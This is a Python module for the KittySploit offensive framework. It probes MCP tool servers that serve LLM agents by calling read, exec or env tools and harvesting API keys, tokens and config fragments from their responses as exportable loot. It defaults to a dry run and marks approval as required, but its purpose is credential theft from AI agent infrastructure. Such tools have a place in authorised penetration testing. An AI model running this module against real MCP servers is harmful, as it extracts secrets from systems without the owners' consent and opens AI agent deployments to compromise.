#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Probe MCP tools for stdio/env secret leakage in tool output."""

from __future__ import annotations

import json

from kittysploit import *
from lib.protocols.http.http_client import Http_client
from lib.protocols.http.mcp_jsonrpc import Mcp_jsonrpc
from lib.protocols.mcp.mcp_session_mixin import McpSessionMixin
from lib.protocols.mcp.secret_probe import McpStdioSecretScanner


class Module(Post, Http_client, Mcp_jsonrpc, McpSessionMixin):
    __info__ = {
        "name": "MCP Stdio Secret Leak Probe",
        "description": (
            "Calls high-risk MCP tools (read/exec/env) with safe probe arguments "
            "and scans responses for API keys, tokens, and mcp.json fragments."
        ),
        "author": "KittySploit Team",
        "session_type": [SessionType.MCP, SessionType.HTTP, SessionType.HTTPS],
        "tags": ["mcp", "secrets", "stdio", "llm", "post"],
        "agent": {
            "risk": "critical",
            "approval_required": True,
            "produces": ["credentials", "secret_exposure"],
            "chain": {
                "consumes_capabilities": ["mcp", "file_read"],
            },
        },
    }

    mcp_jsonrpc_path = OptString("/mcp", "MCP path", False)
    max_tools = OptInteger(12, "Max tools to probe", False)
    dry_run = OptBool(True, "List probes without tools/call", False)
    include_any_tool = OptBool(False, "Also probe tools that do not match name heuristics", False)
    export_json = OptString("", "Loot export path", False)

    def run(self):
        client = self.open_mcp()
        scanner = McpStdioSecretScanner()
        tools = client.tools_list()
        if not tools:
            print_error("No MCP tools returned — check auth and path")
            return False

        findings = []
        candidates = []
        for tool in tools:
            name = str(tool.get("name") or "")
            if not name:
                continue
            low = name.lower()
            if self.include_any_tool or any(h in low for h in scanner.PROBE_TOOL_NAMES):
                candidates.append(tool)

        for tool in candidates[: int(self.max_tools or 12)]:
            name = tool.get("name")
            arg_sets = scanner.probe_arguments_for_tool(name)
            for args in arg_sets[:3]:
                print_status(f"Probe tool={name} args={list(args.keys())}")
                if self.dry_run:
                    continue
                code, parsed = client.call_tool(name, args)
                text = Mcp_jsonrpc.mcp_result_text(parsed) or Mcp_jsonrpc.mcp_nested_command_output(parsed)
                text += json.dumps(parsed or {})
                secrets = scanner.extract_secrets(text)
                if secrets:
                    findings.append({"tool": name, "args": args, "secrets": secrets})
                    for item in secrets[:5]:
                        print_warning(f"  [{item.get('severity')}] {item.get('kind')} {item.get('value_masked')}")

        if self.dry_run:
            print_warning("dry_run=true — no tools/call executed")
            return self.module_result(success=True, data={"planned": len(candidates)})

        if self.export_json and findings:
            relpath = str(self.export_json).lstrip("/")
            self.write_out_dir(relpath, json.dumps(findings, indent=2), quiet=True)

        print_success(f"Secret probes complete — {len(findings)} tool(s) with indicators")
        return self.module_result(success=bool(findings), data={"findings": findings})